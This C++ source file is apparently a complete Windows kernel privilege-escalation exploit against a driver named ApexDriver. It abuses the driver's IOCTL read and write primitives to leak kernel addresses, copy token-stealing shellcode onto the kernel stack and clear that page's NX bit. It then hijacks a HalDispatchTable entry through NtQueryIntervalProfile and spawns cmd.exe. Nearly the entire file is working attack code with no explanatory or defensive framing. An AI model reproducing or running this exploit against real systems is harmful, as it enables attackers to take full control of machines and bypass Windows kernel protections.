#include <iostream>
#include <Windows.h>

#define EPROCESS_ThreadListHead_Offset 0x370
#define ETHREAD_ThreadListEntry_Offset 0x578
#define ETHREAD_Tcb_Offset             0x000
#define ETHREAD_Cid_Offset             0x508
#define CLIENTID_UniqueThread_Offset   0x8

typedef NTSTATUS(WINAPI* _NtQueryIntervalProfile)(
    DWORD junk,
    PULONG buffer
    );

extern "C" void TokenStealing();

void printLastErrorMessage(const char* customMessage) {
    DWORD errorCode = GetLastError(); // Retrieve the last error code
    if (errorCode == 0) {
        printf("%s: No error.\n", customMessage);
        return;
    }

    LPVOID errorMsgBuffer = NULL;

    // Format the error message from the system
    DWORD size = FormatMessageA(
        FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL,                       // No source, use system message table
        errorCode,                  // Error code
        MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT), // Default language
        (LPSTR)&errorMsgBuffer,     // Output buffer
        0,                          // Minimum size
        NULL                        // No arguments
    );

    if (size == 0) {
        printf("%s: Unknown error code %lu.\n", customMessage, errorCode);
    }
    else {
        // Remove trailing newlines from the system message
        char* msg = (char*)errorMsgBuffer;
        for (char* p = msg; *p; p++) {
            if (*p == '\r' || *p == '\n') {
                *p = '\0';
                break;
            }
        }
        printf("%s: (Error %lu) %s\n", customMessage, errorCode, msg);
    }

    // Free the buffer allocated by FormatMessage
    if (errorMsgBuffer) {
        LocalFree(errorMsgBuffer);
    }
}

ULONGLONG readQWORD(ULONGLONG addr, HANDLE driver, PULONGLONG readBuf)
{
    ULONG IoControlCode = 0x223c00;
    PULONGLONG inBuf = readBuf;
    ULONG inBufLength = sizeof(ULONGLONG);
    PULONGLONG outBuf = ((PULONGLONG)((ULONGLONG)readBuf + 0x1000));
    ULONG outBufLength = sizeof(ULONGLONG);
    ULONG lpBytesReturned;

    inBuf[0] = addr;

    BOOL triggerIOCTL;
    triggerIOCTL = DeviceIoControl(driver, IoControlCode, inBuf, inBufLength, outBuf, outBufLength, &lpBytesReturned, NULL);
    if (!triggerIOCTL)
    {
        printLastErrorMessage("[!] Failed to read QWORD");
        exit(1);
    }

    ULONGLONG result = outBuf[0];
    return result;
}

ULONGLONG leakEProcess(ULONG pid, HANDLE driver, PULONGLONG inBuff)
{
    ULONG IoControlCode = 0x2237fc;
    PULONGLONG inBuf = inBuff;
    ULONG inBufLength = sizeof(ULONGLONG);
    PULONGLONG outBuf = ((PULONGLONG)((ULONGLONG)inBuff + 0x1000));
    ULONG outBufLength = sizeof(ULONGLONG);
    ULONG lpBytesReturned;

    inBuf[0] = pid;

    BOOL triggerIOCTL;
    triggerIOCTL = DeviceIoControl(driver, IoControlCode, inBuf, inBufLength, outBuf, outBufLength, &lpBytesReturned, NULL);
    if (!triggerIOCTL)
    {
        printLastErrorMessage("[!] Failed to retrieve EPROCCESS");
        exit(1);
    }

    ULONGLONG result = outBuf[0];
    return result;
}

ULONGLONG walkEProcess(ULONGLONG eProcess, HANDLE driver, PULONGLONG readBuf) {
    DWORD currentTid = GetCurrentThreadId();

    ULONGLONG listHead = eProcess + EPROCESS_ThreadListHead_Offset;
    ULONGLONG flink = readQWORD(listHead, driver, readBuf);

    while (flink != listHead) {
        ULONGLONG ethread = flink - ETHREAD_ThreadListEntry_Offset;

        ULONGLONG uniqueTid = readQWORD(ethread + ETHREAD_Cid_Offset + CLIENTID_UniqueThread_Offset, driver, readBuf);

        if ((DWORD)uniqueTid == currentTid) {
            ULONGLONG kthread = ethread;  // Tcb is at offset 0x0
            printf("[+] Found current thread:\n");
            printf("[+] ETHREAD: 0x%llx\n", ethread);
            printf("[+] KTHREAD: 0x%llx\n", kthread);
            return kthread;
        }

        flink = readQWORD(flink, driver, readBuf);  // Move to next thread
    }

    printLastErrorMessage("[!] Current thread not found in EPROCESS thread list");
    exit(1);
}

ULONGLONG leakNtBase(ULONGLONG kthread, HANDLE driver, PULONGLONG readBuf)
{

    ULONGLONG ntAddr = readQWORD(kthread + 0x2a8, driver, readBuf);
    ULONGLONG baseAddr;
    ULONGLONG signature = 0x00905a4d;
    ULONGLONG searchAddr = (ntAddr - 0x400000) & 0xFFFFFFFFFFFFF000;

    while (TRUE)
    {
        ULONGLONG readData = readQWORD(searchAddr, driver, readBuf);
        ULONGLONG tmp = readData & 0xFFFFFFFF;

        if (tmp == signature)
        {
            baseAddr = searchAddr;
            break;
        }
        searchAddr = searchAddr - 0x1000;
    }
    return baseAddr;
}

ULONGLONG leakPteBase(ULONGLONG ntBase, HANDLE driver, PULONGLONG readBuf)
{

    ULONGLONG pteBaseAddr;
    unsigned char signature[] = { 0x00, 0x00, 0x00, 0x48, 0x23, 0xc8, 0x48, 0xb8 };
    ULONGLONG searchAddr = (ntBase + 0x40000b);

    while (TRUE)
    {
        ULONGLONG readData = readQWORD(searchAddr, driver, readBuf);
        ULONGLONG tmp = readData;
        int comp;
        comp = memcmp(signature, &tmp, sizeof(ULONGLONG));
        if (comp == 0)
        {
            pteBaseAddr = readQWORD(searchAddr + 0x08, driver, readBuf);
            break;
        }
        searchAddr = searchAddr + 0x10;
    }
    return pteBaseAddr;
}

ULONGLONG leakHalDispatchTable(ULONGLONG ntBase, HANDLE driver, PULONGLONG readBuf)
{

    ULONGLONG halDispatchTableAddr;
    unsigned char signature[0x18] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    ULONGLONG searchAddr = (ntBase + 0xe00000);

    while (TRUE)
    {
        ULONGLONG readData = readQWORD(searchAddr, driver, readBuf);
        unsigned char tmp[0x18];
        memcpy(tmp, &readData, sizeof(ULONGLONG));
        readData = readQWORD(searchAddr + 0x08, driver, readBuf);
        memcpy(tmp + 0x08, &readData, sizeof(ULONGLONG));
        readData = readQWORD(searchAddr + 0x10, driver, readBuf);
        memcpy(tmp + 0x10, &readData, sizeof(ULONGLONG));
        int comp;
        comp = memcmp(signature, tmp, 0x18);
        if (comp == 0)
        {
            halDispatchTableAddr = searchAddr + 0x10;//readQWORD(searchAddr + 0x18, driver, readBuf);
            break;
        }
        searchAddr = searchAddr + 0x10;
    }
    return halDispatchTableAddr;
}

ULONGLONG getPteAddress(ULONGLONG addr, ULONGLONG pteBase)
{
    ULONGLONG result = addr >> 9;
    result = result | pteBase;
    result = result & (pteBase + 0x0000007ffffffff8);
    return result;
}

VOID writeQWORD(ULONGLONG addr, HANDLE driver, PULONGLONG readBuf, ULONGLONG what)
{
    ULONG IoControlCode = 0x223c04;
    PULONGLONG inBuf = readBuf;
    ULONG inBufLength = 0x10;
    PULONGLONG outBuf = ((PULONGLONG)((ULONGLONG)readBuf + 0x1000));
    ULONG outBufLength = sizeof(ULONGLONG);
    ULONG lpBytesReturned;

    ((PULONGLONG)inBuf)[0] = addr;
    ((PULONGLONG)((ULONGLONG)inBuf + 0x08))[0] = what;


    BOOL triggerIOCTL;
    triggerIOCTL = DeviceIoControl(driver, IoControlCode, inBuf, inBufLength, outBuf, outBufLength, &lpBytesReturned, NULL);
    if (!triggerIOCTL)
    {
        printLastErrorMessage("[!] Failed to write QWORD");
        exit(1);
    }

    ULONGLONG result = outBuf[0];
    return;

}

int main()
{

    HANDLE apexHandle = CreateFile(L"\\\\.\\ApexDriver", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, NULL, NULL);
    if (apexHandle == INVALID_HANDLE_VALUE)
    {
        printLastErrorMessage("[!] Failed to open file");
        exit(1);
    }
    printf("[+] Successfully obtained the driver handle.\n");

    PULONGLONG readBuf = (PULONGLONG)VirtualAlloc((PULONGLONG)0x000000001a000000, 0x2000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (readBuf == NULL)
    {
        printLastErrorMessage("[!] Failed to allocate buffer memory");
        exit(1);
    }
    memset((PULONGLONG)0x000000001a000000, 0x00, 0x1000);
    memset((PULONGLONG)0x000000001a001000, 0x00, 0x1000);
    printf("[+] Allocated buffer memory: 0x%llx\n", readBuf);

    ULONG pid = GetCurrentProcessId();
    printf("[+] Current Process Id: %lu\n", pid);
    ULONGLONG eProcess = leakEProcess(pid, apexHandle, readBuf);
    printf("[+] Current EPROCESS located at: 0x%llx\n", eProcess);

    ULONGLONG kThread = walkEProcess(eProcess, apexHandle, readBuf);


    printf("[+] KTHREAD located at: 0x%llx\n", kThread);

    ULONGLONG ntBase = leakNtBase(kThread, apexHandle, readBuf);
    printf("[+] NT Base Address: 0x%llx\n", ntBase);

    ULONGLONG pteBase = leakPteBase(ntBase, apexHandle, readBuf);
    printf("[+] PTE Base Address: 0x%llx\n", pteBase);

    ULONGLONG kStack = readQWORD(kThread + 0x38, apexHandle, readBuf);
    printf("[+] Kernel Stack Base: 0x%llx\n", kStack);

    kStack = kStack - 0x100;

    ULONGLONG kStackPteVa = getPteAddress(kStack, pteBase);
    printf("[+] PTE Address of Kernel Stack: 0x%llx\n", kStackPteVa);
    ULONGLONG kStackPte = readQWORD(kStackPteVa, apexHandle, readBuf);
    printf("[+] PTE Entry of Kernel Stack: 0x%llx\n", kStackPte);
    getchar();

    printf("[+] Writing shellcode to Kernel Stack.....\n");
    ULONGLONG* tokensteal = (ULONGLONG*)TokenStealing;
    ULONGLONG writeWhat = (ULONGLONG)tokensteal[0];
    writeQWORD(kStack, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[1];
    writeQWORD(kStack + 0x08, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[2];
    writeQWORD(kStack + 0x10, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[3];
    writeQWORD(kStack + 0x18, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[4];
    writeQWORD(kStack + 0x20, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[5];
    writeQWORD(kStack + 0x28, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[6];
    writeQWORD(kStack + 0x30, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[7];
    writeQWORD(kStack + 0x38, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[8];
    writeQWORD(kStack + 0x40, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[9];
    writeQWORD(kStack + 0x48, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[10];
    writeQWORD(kStack + 0x50, apexHandle, readBuf, writeWhat);
    writeWhat = (ULONGLONG)tokensteal[11];
    writeQWORD(kStack + 0x58, apexHandle, readBuf, writeWhat);

    printf("[+] Allocating memory for HalDispatchTable restore.\n");
    PULONGLONG restoreBuf = (PULONGLONG)VirtualAlloc((PULONGLONG)0x000000002b000000, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (readBuf == NULL)
    {
        printLastErrorMessage("[!] Failed to allocate buffer memory");
        exit(1);
    }
    memset((PULONGLONG)0x000000002b000000, 0x00, 0x1000);
    getchar();

   printf("[+] Flipping NX bit on Kstack...\n");
   writeWhat = kStackPte ^ (1ULL << 63);
   writeQWORD(kStackPteVa, apexHandle, readBuf, writeWhat);
   ULONGLONG newkStackPte = readQWORD(kStackPteVa, apexHandle, readBuf);
   printf("[+] Modified PTE Entry of Kernel Stack: 0x%llx\n", newkStackPte);
   getchar();

   ULONGLONG halDispatchTable = leakHalDispatchTable(ntBase, apexHandle, readBuf);
   printf("[+] found HalDispatchTable at: 0x%llx\n", halDispatchTable);
   ULONGLONG haliQuerySystemInformation = readQWORD(halDispatchTable + 0x08, apexHandle, readBuf);
   printf("[+] HaliQuerySystemInformaton Address: 0x%llx\n", haliQuerySystemInformation);
   getchar();

   restoreBuf[0] = haliQuerySystemInformation;
   printf("[+] Hijacking HaliQuerySystemInformation...\n");
   writeQWORD(halDispatchTable + 0x08, apexHandle, readBuf, kStack);

   _NtQueryIntervalProfile pNtQueryIntervalProfile = (_NtQueryIntervalProfile)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryIntervalProfile");
   if (!pNtQueryIntervalProfile)
   {
       printLastErrorMessage("[!] Error while resolving NtQueryIntervalProfile");
       exit(1);
   }
   ULONG trash;
   pNtQueryIntervalProfile(2, &trash);
   Sleep(2000);

   writeQWORD(halDispatchTable + 0x08, apexHandle, readBuf, haliQuerySystemInformation);
   const char* notcmd = "start cmd.exe";

   system(notcmd);

    if (!VirtualFree(readBuf, 0, MEM_RELEASE))
    {
        printLastErrorMessage("[!] Release of readBuf failed");
        return 1;
    }

    if (!VirtualFree(restoreBuf, 0, MEM_RELEASE))
    {
        printLastErrorMessage("[!] Release of restoreBuf failed");
        return 1;
    }

    if (!CloseHandle(apexHandle))
    {
        printLastErrorMessage("[!] Release of driver handle failed");
        return 1;
    }

   return 0;
}